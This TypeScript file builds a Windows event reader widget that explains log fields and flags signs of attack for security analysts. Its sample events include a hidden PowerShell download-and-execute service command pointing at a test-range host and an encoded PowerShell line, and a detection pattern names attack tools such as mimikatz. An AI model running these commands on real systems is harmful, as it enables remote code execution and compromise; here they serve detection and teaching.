// Security widgets for ```explore blocks.
// winevent: paste a Windows event (XML from Get-WinEvent/wevtutil, or the
// "Name: Value" text Event Viewer shows) and read every field in plain English,
// with the details a SOC analyst would flag.
import { ico } from './icons';

const esc = (s: string) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');

type Ev = { id: number; channel: string; computer: string; time: string; data: Record<string, string> };
type Flag = { level: 'bad' | 'warn' | 'ok'; text: string };

const EVENTS: Record<string, { name: string; what: string }> = {
  'Security:4624': { name: 'An account was successfully logged on', what: 'Someone got in. Who (TargetUserName), how (LogonType) and from where (IpAddress, WorkstationName) decide whether that is normal.' },
  'Security:4625': { name: 'An account failed to log on', what: 'A logon was refused. One failure is a typo; many from one source is guessing, and one source trying many accounts is spraying.' },
  'Security:4634': { name: 'An account was logged off', what: 'The end of a logon session. Match TargetLogonId with the 4624 to get the session length.' },
  'Security:4648': { name: 'A logon was attempted using explicit credentials', what: 'A process used a different account than its own (runas, mapping a drive as someone else). Common for admins, and for lateral movement.' },
  'Security:4672': { name: 'Special privileges assigned to new logon', what: 'The new logon is admin-equivalent (debug, backup, take ownership...). Logged right after the matching 4624.' },
  'Security:4688': { name: 'A new process has been created', what: 'A program started. The parent, the path and the command line are where attacks show.' },
  'Security:4697': { name: 'A service was installed in the system', what: 'A new service: a common way to run code as SYSTEM and to persist.' },
  'Security:4698': { name: 'A scheduled task was created', what: 'A new scheduled task: a common persistence method.' },
  'Security:4720': { name: 'A user account was created', what: 'A new account. Check that a change or onboarding ticket explains it.' },
  'Security:4726': { name: 'A user account was deleted', what: 'An account was removed. Attackers sometimes delete the account they used.' },
  'Security:4728': { name: 'A member was added to a security-enabled global group', what: 'Someone was added to a domain group. Domain Admins (RID 512) is the one that matters most.' },
  'Security:4732': { name: 'A member was added to a security-enabled local group', what: 'Someone was added to a local group, such as Administrators (S-1-5-32-544).' },
  'Security:4756': { name: 'A member was added to a security-enabled universal group', what: 'Someone was added to a universal group, such as Enterprise Admins (RID 519).' },
  'Security:4740': { name: 'A user account was locked out', what: 'Too many bad passwords. CallerComputerName says where they came from.' },
  'Security:4768': { name: 'A Kerberos authentication ticket (TGT) was requested', what: 'The first step of a Kerberos logon, recorded on a domain controller.' },
  'Security:4769': { name: 'A Kerberos service ticket was requested', what: 'A client asked for a ticket to a service. Many of these with RC4 is the sign of Kerberoasting.' },
  'Security:4771': { name: 'Kerberos pre-authentication failed', what: 'The Kerberos version of a failed logon (usually a wrong password), recorded on a domain controller.' },
  'Security:4776': { name: 'The computer attempted to validate the credentials for an account', what: 'An NTLM logon checked by a domain controller (or locally).' },
  'Security:4719': { name: 'System audit policy was changed', what: 'The audit settings changed. An attacker may be turning off logging.' },
  'Security:1102': { name: 'The audit log was cleared', what: 'Someone cleared the Security log. Almost never legitimate.' },
  'System:7045': { name: 'A service was installed in the system', what: 'A new service (System log version of 4697).' },
  'System:104': { name: 'The log file was cleared', what: 'Another event log was cleared.' },
  'System:7040': { name: 'The start type of a service was changed', what: 'A service was switched to disabled, manual or automatic.' },
  'PowerShell:4104': { name: 'Creating Scriptblock text', what: 'The actual PowerShell code that ran, recorded after any decoding, which is why it catches obfuscated scripts.' },
  'Sysmon:1': { name: 'Process creation', what: 'A program started, with its hash, parent and full command line.' },
  'Sysmon:3': { name: 'Network connection', what: 'A process opened a network connection.' },
  'Sysmon:11': { name: 'File created', what: 'A process created or overwrote a file.' },
  'Sysmon:13': { name: 'Registry value set', what: 'A registry value was written, for example a Run key for persistence.' },
  'Sysmon:22': { name: 'DNS query', what: 'A process looked up a name.' },
};

const LOGON: Record<string, string> = {
  '2': 'Interactive: at the keyboard (or a console session)',
  '3': 'Network: file shares, SMB, many remote admin tools',
  '4': 'Batch: a scheduled task',
  '5': 'Service: a service starting under this account',
  '7': 'Unlock: the screen was unlocked',
  '8': 'NetworkCleartext: the password crossed the network in clear (old basic auth)',
  '9': 'NewCredentials: runas /netonly',
  '10': 'RemoteInteractive: RDP',
  '11': 'CachedInteractive: logged on with cached domain credentials (no DC reached)',
};

const STATUS: Record<string, string> = {
  '0xc000006d': 'bad user name or password (generic; read SubStatus)',
  '0xc000006a': 'wrong password for an account that exists',
  '0xc0000064': 'no such user',
  '0xc0000072': 'account disabled',
  '0xc0000234': 'account locked out',
  '0xc0000071': 'password expired',
  '0xc0000224': 'user must change password at next logon',
  '0xc0000193': 'account expired',
  '0xc000006f': 'logon outside allowed hours',
  '0xc0000070': 'logon from a workstation the account may not use',
  '0xc000015b': 'logon type not granted to this account',
  '0xc0000133': 'clock difference between client and DC too large',
  '0x0': 'success',
};

const KRB_STATUS: Record<string, string> = {
  '0x0': 'success',
  '0x6': 'unknown user name',
  '0x12': 'account disabled, expired or locked out',
  '0x17': 'password expired',
  '0x18': 'wrong password (pre-authentication failed)',
  '0x25': 'clock skew too great',
};

const ENC: Record<string, string> = {
  '0x1': 'DES-CBC-CRC (broken; should be disabled)',
  '0x3': 'DES-CBC-MD5 (broken; should be disabled)',
  '0x11': 'AES128',
  '0x12': 'AES256',
  '0x17': 'RC4-HMAC (crackable offline: the Kerberoasting choice)',
  '0x18': 'RC4-HMAC-EXP',
  '0xffffffff': 'none (the request failed)',
};

const PCT: Record<string, string> = {
  '%%1842': 'Yes', '%%1843': 'No',
  '%%1936': 'Type 1: full token, UAC off or the built-in Administrator',
  '%%1937': 'Type 2: elevated (Run as administrator)',
  '%%1938': 'Type 3: limited (normal, not elevated)',
};

const FIELD: Record<string, string> = {
  SubjectUserName: 'the account that did the action',
  SubjectDomainName: 'domain of the account that did the action',
  SubjectLogonId: 'session of the account that did it: match it with a 4624 TargetLogonId',
  TargetUserName: 'the account the event is about (the one logging on, created or added)',
  TargetDomainName: 'domain of that account',
  TargetLogonId: 'ID of the new session: later events from this session carry it',
  LogonType: 'how the logon happened',
  IpAddress: 'where the logon came from',
  IpPort: 'source port (0 for local logons)',
  WorkstationName: 'name the client gave for itself (it can lie)',
  LogonProcessName: 'which logon process handled it',
  AuthenticationPackageName: 'Kerberos, NTLM or Negotiate',
  LmPackageName: 'NTLM version, when NTLM was used',
  ProcessName: 'program that asked for the logon',
  NewProcessName: 'the program that started',
  ParentProcessName: 'the program that started it',
  CommandLine: 'full command line (needs the "include command line" policy)',
  TokenElevationType: 'how much admin right the new process has',
  ElevatedToken: 'whether the logon has admin rights',
  Status: 'result code',
  SubStatus: 'the precise reason for the failure',
  FailureReason: 'reason in words',
  ServiceName: 'the service (for 4769: the account whose password encrypts the ticket)',
  TicketEncryptionType: 'cipher of the ticket',
  TicketOptions: 'Kerberos flags (0x40810000 is the usual value for service tickets)',
  PreAuthType: 'Kerberos pre-authentication (0 means none)',
  MemberName: 'distinguished name of the account added',
  MemberSid: 'SID of the account added',
  TargetSid: 'SID of the group or account the event is about',
  ImagePath: 'program the service runs',
  ServiceFileName: 'program the service runs',
  TaskName: 'name of the scheduled task',
  ScriptBlockText: 'the PowerShell code that ran',
  Image: 'the program',
  ParentImage: 'the program that started it',
  ParentCommandLine: 'command line of the parent',
  User: 'account the process runs as',
  Hashes: 'file hashes: look them up in threat intelligence',
  DestinationIp: 'address it connected to',
  DestinationPort: 'port it connected to',
  QueryName: 'name looked up',
  TargetObject: 'registry key written',
  TargetFilename: 'file created',
  CallerComputerName: 'computer the bad passwords came from',
};

const SAMPLES: { label: string; ev: Ev }[] = [
  { label: '4624 RDP logon', ev: { id: 4624, channel: 'Security', computer: 'ts02.corp.local', time: '2026-12-18T02:45:09.112Z', data: { SubjectUserName: 'TS02$', SubjectDomainName: 'CORP', TargetUserName: 'j.novak', TargetDomainName: 'CORP', TargetLogonId: '0x3e71a2f', LogonType: '10', LogonProcessName: 'User32', AuthenticationPackageName: 'Negotiate', WorkstationName: 'TS02', ProcessName: 'C:\\Windows\\System32\\svchost.exe', IpAddress: '91.92.240.11', IpPort: '0', ElevatedToken: '%%1843' } } },
  { label: '4625 failed logon', ev: { id: 4625, channel: 'Security', computer: 'fs01.corp.local', time: '2026-12-18T08:01:44.530Z', data: { SubjectUserName: '-', TargetUserName: 'administrator', TargetDomainName: 'CORP', Status: '0xc000006d', FailureReason: '%%2313', SubStatus: '0xc000006a', LogonType: '3', LogonProcessName: 'NtLmSsp', AuthenticationPackageName: 'NTLM', WorkstationName: '-', LmPackageName: '-', IpAddress: '10.20.6.31', IpPort: '50812' } } },
  { label: '4769 RC4 ticket', ev: { id: 4769, channel: 'Security', computer: 'dc01.corp.local', time: '2026-12-18T14:22:03.008Z', data: { TargetUserName: 'd.kovac@CORP.LOCAL', TargetDomainName: 'CORP.LOCAL', ServiceName: 'svc_sql', TicketOptions: '0x40810000', TicketEncryptionType: '0x17', IpAddress: '::ffff:10.20.6.31', IpPort: '51544', Status: '0x0' } } },
  { label: '4768 no pre-auth', ev: { id: 4768, channel: 'Security', computer: 'dc01.corp.local', time: '2026-12-18T14:30:11.201Z', data: { TargetUserName: 'svc_legacy', TargetDomainName: 'CORP', ServiceName: 'krbtgt', TicketOptions: '0x40800010', Status: '0x0', TicketEncryptionType: '0x17', PreAuthType: '0', IpAddress: '::ffff:10.20.6.31' } } },
  { label: '4688 encoded PowerShell', ev: { id: 4688, channel: 'Security', computer: 'FIN-LT-0208.corp.local', time: '2026-12-18T09:14:52.400Z', data: { SubjectUserName: 'a.balan', SubjectDomainName: 'CORP', NewProcessName: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', TokenElevationType: '%%1938', ParentProcessName: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', CommandLine: 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA' } } },
  { label: '4728 Domain Admins', ev: { id: 4728, channel: 'Security', computer: 'dc02.corp.local', time: '2026-12-18T03:11:02.660Z', data: { MemberName: 'CN=svc_update2,CN=Users,DC=corp,DC=local', MemberSid: 'S-1-5-21-3623811015-3361044348-30300820-1622', TargetUserName: 'Domain Admins', TargetDomainName: 'CORP', TargetSid: 'S-1-5-21-3623811015-3361044348-30300820-512', SubjectUserName: 'helpdesk.k', SubjectDomainName: 'CORP' } } },
  { label: '7045 new service', ev: { id: 7045, channel: 'System', computer: 'srv-app-07.corp.local', time: '2026-12-18T11:02:40.000Z', data: { ServiceName: 'xQzRtv', ImagePath: '%COMSPEC% /c powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString(\'http://198.18.7.23/a.ps1\')"', ServiceType: 'user mode service', StartType: 'demand start', AccountName: 'LocalSystem' } } },
  { label: '1102 log cleared', ev: { id: 1102, channel: 'Security', computer: 'dc02.corp.local', time: '2026-12-18T03:20:15.000Z', data: { SubjectUserName: 'helpdesk.k', SubjectDomainName: 'CORP', SubjectLogonId: '0x8d2f11' } } },
  { label: 'Sysmon 1 process', ev: { id: 1, channel: 'Sysmon', computer: 'SRV-APP-07.corp.local', time: '2026-12-18T11:01:58.310Z', data: { Image: 'C:\\Windows\\System32\\cmd.exe', CommandLine: 'cmd.exe /c whoami /all', User: 'IIS APPPOOL\\AppPool01', ParentImage: 'C:\\Windows\\System32\\inetsrv\\w3wp.exe', Hashes: 'SHA256=B99D61D874728EDC0918CA0EB10EAB93D381E7367E377406E65963366C874450' } } },
];

const CHANNEL_NAME: Record<string, string> = {
  Security: 'Security',
  System: 'System',
  PowerShell: 'Microsoft-Windows-PowerShell/Operational',
  Sysmon: 'Microsoft-Windows-Sysmon/Operational',
};

function toXml(e: Ev) {
  const provider = { Security: 'Microsoft-Windows-Security-Auditing', System: 'Service Control Manager', PowerShell: 'Microsoft-Windows-PowerShell', Sysmon: 'Microsoft-Windows-Sysmon' }[e.channel] || '';
  return `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="${provider}" />
    <EventID>${e.id}</EventID>
    <TimeCreated SystemTime="${e.time}" />
    <Channel>${CHANNEL_NAME[e.channel]}</Channel>
    <Computer>${e.computer}</Computer>
  </System>
  <EventData>
${Object.entries(e.data).map(([k, v]) => `    <Data Name="${k}">${esc(v)}</Data>`).join('\n')}
  </EventData>
</Event>`;
}

function shortChannel(c: string) {
  if (/sysmon/i.test(c)) return 'Sysmon';
  if (/powershell/i.test(c)) return 'PowerShell';
  if (/^system$/i.test(c)) return 'System';
  return c ? 'Security' : '';
}

function parse(src: string): Ev | null {
  src = src.trim();
  if (!src) return null;
  if (src.startsWith('<')) {
    const doc = new DOMParser().parseFromString(src.replace(/xmlns="[^"]*"/, ''), 'application/xml');
    if (doc.querySelector('parsererror')) return null;
    const id = Number(doc.querySelector('EventID')?.textContent);
    if (!id) return null;
    const data: Record<string, string> = {};
    doc.querySelectorAll('EventData > Data, UserData *').forEach((d, i) => {
      const name = d.getAttribute('Name') || (d.children.length ? '' : d.tagName);
      if (name) data[name] = (d.textContent || '').trim();
      else if (!d.children.length && d.textContent) data['Data' + i] = d.textContent.trim();
    });
    const channel = doc.querySelector('Channel')?.textContent || '';
    return { id, channel: shortChannel(channel) || 'Security', computer: doc.querySelector('Computer')?.textContent || '', time: doc.querySelector('TimeCreated')?.getAttribute('SystemTime') || '', data };
  }
  // "Name: Value" lines, as Event Viewer's text view or Format-List print them
  const data: Record<string, string> = {};
  let id = 0, channel = '', computer = '', time = '';
  for (const line of src.split('\n')) {
    const m = line.match(/^\s*([A-Za-z][\w ]*?)\s*[:=]\s*(.*)$/);
    if (!m) continue;
    const k = m[1].replace(/\s+/g, ''), v = m[2].trim();
    if (/^(EventID|Id)$/i.test(k)) id = Number(v);
    else if (/^(LogName|Channel)$/i.test(k)) channel = v;
    else if (/^Computer(Name)?$/i.test(k) && !data.Computer) computer = v;
    else if (/^(Date|TimeCreated)$/i.test(k)) time = v;
    else if (v) data[ALIAS[k.toLowerCase()] || k] = v;
  }
  if (!id) { const n = src.match(/\b(4[67]\d\d|1102|7045|7040|104)\b/); if (n) id = Number(n[1]); }
  if (!id) return null;
  if (!channel) channel = data.Image || data.ParentImage ? 'Sysmon' : id === 4104 ? 'PowerShell' : id >= 7000 || id === 104 ? 'System' : 'Security';
  return { id, channel: shortChannel(channel), computer, time, data };
}

// Event Viewer's friendly labels -> field names
const ALIAS: Record<string, string> = {
  accountname: 'TargetUserName', accountdomain: 'TargetDomainName', logontype: 'LogonType', sourcenetworkaddress: 'IpAddress',
  sourceport: 'IpPort', workstationname: 'WorkstationName', logonprocess: 'LogonProcessName', authenticationpackage: 'AuthenticationPackageName',
  status: 'Status', substatus: 'SubStatus', failurereason: 'FailureReason', processname: 'ProcessName', newprocessname: 'NewProcessName',
  creatorprocessname: 'ParentProcessName', processcommandline: 'CommandLine', tokenelevationtype: 'TokenElevationType',
  servicename: 'ServiceName', ticketencryptiontype: 'TicketEncryptionType', ticketoptions: 'TicketOptions', clientaddress: 'IpAddress',
  elevatedtoken: 'ElevatedToken', packagename: 'LmPackageName', 'packagename(ntlmonly)': 'LmPackageName', servicefilename: 'ImagePath',
  callercomputername: 'CallerComputerName', securityid: 'TargetSid', preauthenticationtype: 'PreAuthType',
};

function ipKind(ip: string) {
  ip = ip.replace(/^::ffff:/, '');
  if (!ip || ip === '-') return 'none: a local logon, or the field was not filled in';
  if (ip === '127.0.0.1' || ip === '::1') return 'loopback: the machine itself';
  if (/^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.)/.test(ip)) return 'internal (private range)';
  if (/^169\.254\./.test(ip)) return 'link-local: no DHCP answer';
  if (/^100\.(6[4-9]|[7-9]\d|1[01]\d|12[0-7])\./.test(ip)) return 'carrier-grade NAT range (also Tailscale)';
  if (/^(198\.1[89]|192\.0\.2|198\.51\.100|203\.0\.113)\./.test(ip)) return 'documentation or test range';
  return 'public internet address';
}

function decodeEnc(cmd: string) {
  const m = cmd.match(/\s-e(?:nc?|ncodedcommand)?\s+([A-Za-z0-9+/=]{8,})/i);
  if (!m) return '';
  try {
    const bin = atob(m[1]);
    const bytes = Uint8Array.from(bin, (c) => c.charCodeAt(0));
    return new TextDecoder('utf-16le').decode(bytes);
  } catch {
    return '';
  }
}

const SUSPICIOUS = /(\biex\b|invoke-expression|downloadstring|downloadfile|invoke-webrequest|frombase64string|net\.webclient|bitsadmin|certutil.+-urlcache|mshta|rundll32|regsvr32|-w(indowstyle)? hidden|-nop\b|-noprofile|bypass|mimikatz|sekurlsa|whoami \/all|vssadmin.+delete)/gi;

function explain(e: Ev): { rows: [string, string, string][]; flags: Flag[] } {
  const d = e.data, flags: Flag[] = [], rows: [string, string, string][] = [];
  const low = (v?: string) => (v || '').toLowerCase();
  for (const [k, v] of Object.entries(d)) {
    let meaning = '';
    const lv = low(v);
    if (k === 'LogonType') meaning = LOGON[v] || 'unknown type';
    else if ((k === 'Status' || k === 'SubStatus') && (e.id === 4768 || e.id === 4769 || e.id === 4771)) meaning = KRB_STATUS[lv] || '';
    else if (k === 'Status' || k === 'SubStatus') meaning = STATUS[lv] || '';
    else if (k === 'TicketEncryptionType') meaning = ENC[lv] || '';
    else if (k === 'IpAddress') meaning = ipKind(v);
    else if (PCT[v]) meaning = PCT[v];
    else if (k === 'FailureReason' && v === '%%2313') meaning = 'Unknown user name or bad password';
    else if (k === 'PreAuthType') meaning = v === '0' ? 'none: anyone can request this account\'s ticket' : v === '2' ? 'encrypted timestamp (normal)' : v === '15' || v === '16' || v === '17' ? 'certificate (PKINIT)' : '';
    else if (k === 'TargetSid' || k === 'MemberSid') meaning = /-512$/.test(v) ? 'Domain Admins' : /-519$/.test(v) ? 'Enterprise Admins' : /-518$/.test(v) ? 'Schema Admins' : v === 'S-1-5-32-544' ? 'local Administrators' : /-500$/.test(v) ? 'the built-in Administrator' : '';
    else if (k === 'CommandLine' || k === 'ImagePath') {
      const dec = decodeEnc(v);
      if (dec) meaning = 'decoded -enc: ' + dec;
    }
    rows.push([k, v, [FIELD[k], meaning].filter(Boolean).join(' · ')]);
  }

  const lt = d.LogonType, ip = (d.IpAddress || '').replace(/^::ffff:/, '');
  const pub = ipKind(ip) === 'public internet address';
  if (e.id === 4624 || e.id === 4625) {
    if (pub && (lt === '10' || lt === '3')) flags.push({ level: 'bad', text: `${e.id === 4625 ? 'A failed' : 'A successful'} ${lt === '10' ? 'RDP' : 'network'} logon from a public internet address. RDP and SMB should not be reachable from the internet; check the firewall or NAT.` });
    if (lt === '8') flags.push({ level: 'bad', text: 'Logon type 8: the password crossed the network in clear text.' });
    if (low(d.LmPackageName).includes('ntlm v1')) flags.push({ level: 'bad', text: 'NTLMv1 is crackable. Windows 11 24H2 and Windows Server 2025 no longer support it at all, so whatever still uses it is an old system: find it and replace or reconfigure it.' });
    if (d.AuthenticationPackageName === 'NTLM' && e.id === 4624 && lt === '3') flags.push({ level: 'warn', text: 'NTLM network logon. Normal for some old systems, but pass-the-hash uses NTLM: compare with what this host usually does.' });
    if (/^(administrator|admin)$/i.test(d.TargetUserName || '')) flags.push({ level: 'warn', text: 'The built-in Administrator name is the first one guessers try. With LAPS each machine has its own random password for it.' });
  }
  if (e.id === 4625) {
    const sub = low(d.SubStatus);
    if (sub === '0xc000006a') flags.push({ level: 'warn', text: 'The account exists and the password was wrong. Many of these for one account is guessing; one per account across many accounts is spraying.' });
    if (sub === '0xc0000064') flags.push({ level: 'warn', text: 'The user name does not exist: typical of guessing from a name list.' });
    flags.push({ level: 'ok', text: `Next step: count 4625s from ${ip || 'this source'} and look for a 4624 from it afterwards. A success after failures is the moment that matters.` });
  }
  if (e.id === 4624 && d.ElevatedToken === '%%1842') flags.push({ level: 'warn', text: 'The logon has admin rights (a 4672 will follow). Admin logons belong on admin workstations and servers, not on user PCs.' });
  if (e.id === 4769 || e.id === 4768) {
    const enc = low(d.TicketEncryptionType);
    if ((enc === '0x17' || enc === '0x18') && e.id === 4768) flags.push({ level: 'warn', text: 'The TGT was issued with RC4. In a domain that supports AES this means the account or the client is old or misconfigured, and RC4 tickets are easier to crack. Since the 2026 Windows updates (CVE-2026-20833), domain controllers move to AES-only by default for accounts without explicit encryption types; RC4 that still works was usually allowed on purpose, and KDCSVC events 201 and 205 in the System log point at what still depends on it.' });
    else if (enc === '0x17' || enc === '0x18') flags.push({ level: 'bad', text: `RC4 ticket for ${d.ServiceName || 'the service'}. In a domain that supports AES, RC4 requests are a Kerberoasting sign, especially many in a short time from one client. Since the 2026 Windows updates, domain controllers stop handing out RC4 service tickets by default, so an RC4 ticket now also means someone allowed RC4 for this account (msDS-SupportedEncryptionTypes): check whether it still needs it.` });
    if (enc === '0x1' || enc === '0x3') flags.push({ level: 'bad', text: 'DES encryption: broken, and should be disabled everywhere.' });
    if (e.id === 4769 && /\$$/.test(d.ServiceName || '')) flags.push({ level: 'ok', text: 'The service is a computer account (ends with $). Computer passwords are long and random, so roasting them is pointless.' });
  }
  if (e.id === 4768 && d.PreAuthType === '0') flags.push({ level: 'bad', text: `Pre-authentication is off for ${d.TargetUserName}. Anyone can request a ticket for it and crack it offline: AS-REP roasting. Turn on "require Kerberos pre-authentication".` });
  if ([4728, 4732, 4756].includes(e.id)) {
    const sid = d.TargetSid || '';
    if (/-(512|519|518)$/.test(sid) || sid === 'S-1-5-32-544' || /admins|administrators/i.test(d.TargetUserName || '')) flags.push({ level: 'bad', text: `Added to ${d.TargetUserName}. Changes to admin groups should match a change ticket; check who did it (${d.SubjectUserName || 'SubjectUserName'}) and from where.` });
  }
  if (e.id === 1102 || e.id === 104) flags.push({ level: 'bad', text: `The log was cleared by ${d.SubjectUserName || 'someone'}. Attackers clear logs to hide; your SIEM copy is now the only record. Find that account's logons just before.` });
  if (e.id === 4719) flags.push({ level: 'bad', text: 'Audit policy changed: check which category was turned off.' });
  const cmd = [d.CommandLine, d.ImagePath, d.ScriptBlockText, d.ServiceFileName].filter(Boolean).join(' ');
  const hits = [...new Set((cmd.match(SUSPICIOUS) || []).map((x) => x.toLowerCase()))];
  const dec = decodeEnc(cmd);
  const decHits = dec ? [...new Set((dec.match(SUSPICIOUS) || []).map((x) => x.toLowerCase()))] : [];
  if (dec) flags.push({ level: 'bad', text: `The command is Base64-encoded with -enc, which hides it from a quick look. Decoded: ${dec}` });
  if (hits.length || decHits.length) flags.push({ level: 'bad', text: `Suspicious keywords: ${[...hits, ...decHits].join(', ')}.` });
  const parent = low(d.ParentProcessName || d.ParentImage);
  const child = low(d.NewProcessName || d.Image);
  if (/\\(winword|excel|powerpnt|outlook|msaccess|onenote)\.exe$/.test(parent) && /\\(powershell|pwsh|cmd|wscript|cscript|mshta|rundll32|regsvr32)\.exe$/.test(child)) flags.push({ level: 'bad', text: 'An Office program started a shell or script host. That is how macro malware runs; the ASR rule "Block Office applications from creating child processes" stops it.' });
  if (/\\(w3wp|httpd|nginx|tomcat\d*|java|php-cgi|sqlservr)\.exe$/.test(parent) && /\\(powershell|pwsh|cmd)\.exe$/.test(child)) flags.push({ level: 'bad', text: 'A web or database server process started a shell: the sign of a web shell or an exploited application.' });
  if (/\\(users\\[^\\]+\\(appdata|downloads|desktop)|programdata|windows\\temp|\$recycle)/.test(child) || /\\(users\\[^\\]+\\appdata|programdata|windows\\temp)\\/i.test(d.ImagePath || '')) flags.push({ level: 'warn', text: 'The program runs from a user-writable folder. Legitimate software usually lives in Program Files or System32.' });
  if (e.id === 7045 || e.id === 4697) {
    if (/^[A-Za-z0-9]{5,10}$/.test(d.ServiceName || '') && !/[aeiou]{1}.*[aeiou]/i.test(d.ServiceName || '')) flags.push({ level: 'warn', text: 'A short random-looking service name, typical of remote execution tools such as PsExec clones and Metasploit.' });
    if (/%comspec%|cmd(\.exe)? \/c|powershell/i.test(d.ImagePath || d.ServiceFileName || '')) flags.push({ level: 'bad', text: 'The service runs cmd or PowerShell directly instead of a service program: a classic way to run one command as SYSTEM.' });
  }
  if (e.channel === 'Sysmon') flags.push({ level: 'ok', text: 'Sysmon events come from Sysinternals Sysmon or, on Windows 11 and Windows Server 2025, from the optional built-in Sysmon feature (Optional features, or DISM). Either way they land in Microsoft-Windows-Sysmon/Operational with the same event IDs, and either way they only exist if someone installed a configuration first.' });
  if (d.TokenElevationType === '%%1936' && e.id === 4688) flags.push({ level: 'warn', text: 'Full token with UAC not in the way: the built-in Administrator or UAC turned off.' });
  if (!flags.some((f) => f.level !== 'ok')) flags.unshift({ level: 'ok', text: 'Nothing in this one event stands out. Whether it is normal depends on context: the time, the account\'s usual behaviour and the events around it.' });
  return { rows, flags };
}

function winEventExplorer(el: HTMLElement) {
  el.innerHTML = `
    <div class="ex-head">Windows event reader <span class="muted">pick a sample or paste an event (XML or the text from Event Viewer)</span></div>
    <div class="ex-seg ex-presets" role="group" aria-label="Samples">${SAMPLES.map((s, i) => `<button type="button" data-i="${i}">${esc(s.label)}</button>`).join('')}</div>
    <textarea class="ex-we-in" rows="8" spellcheck="false" aria-label="Windows event, XML or text"></textarea>
    <div class="ex-we-out" aria-live="polite"></div>`;
  const ta = el.querySelector<HTMLTextAreaElement>('.ex-we-in')!;
  const out = el.querySelector<HTMLElement>('.ex-we-out')!;
  const btns = [...el.querySelectorAll<HTMLButtonElement>('[data-i]')];
  function render() {
    const e = parse(ta.value);
    if (!e) {
      out.innerHTML = '<p class="muted">Could not read an event ID. Paste the XML (Event Viewer, Details tab, XML View; or Get-WinEvent ... | % { $_.ToXml() }) or lines like "Logon Type: 3".</p>';
      return;
    }
    const info = EVENTS[`${e.channel}:${e.id}`];
    const { rows, flags } = explain(e);
    out.innerHTML = `
      <p class="ex-we-title"><b>${e.id}</b> ${esc(info?.name || 'Event not in this reader\'s list')} <span class="muted">${esc(e.channel)}${e.computer ? ' · ' + esc(e.computer) : ''}${e.time ? ' · ' + esc(e.time) : ''}</span></p>
      ${info ? `<p class="ex-note">${esc(info.what)}</p>` : ''}
      <ul class="ex-we-flags">${flags.map((f) => `<li class="${f.level}"><b>${ico(f.level === 'bad' ? 'close' : f.level === 'warn' ? 'priority' : 'circle')}</b> ${esc(f.text)}</li>`).join('')}</ul>
      <div class="ex-we-wrap"><table class="ex-we-tab"><thead><tr><th>Field</th><th>Value</th><th>What it means</th></tr></thead><tbody>
      ${rows.map(([k, v, m]) => `<tr><td><code>${esc(k)}</code></td><td class="ex-we-v">${esc(v)}</td><td>${esc(m)}</td></tr>`).join('')}
      </tbody></table></div>`;
  }
  const load = (i: number) => {
    ta.value = toXml(SAMPLES[i].ev);
    btns.forEach((b) => b.classList.toggle('on', Number(b.dataset.i) === i));
    render();
  };
  btns.forEach((b) => b.addEventListener('click', () => load(Number(b.dataset.i))));
  ta.addEventListener('input', () => { btns.forEach((b) => b.classList.remove('on')); render(); });
  load(0);
}

export const SEC_WIDGETS: Record<string, (el: HTMLElement, args: string[], data: string) => void> = {
  winevent: winEventExplorer,
};
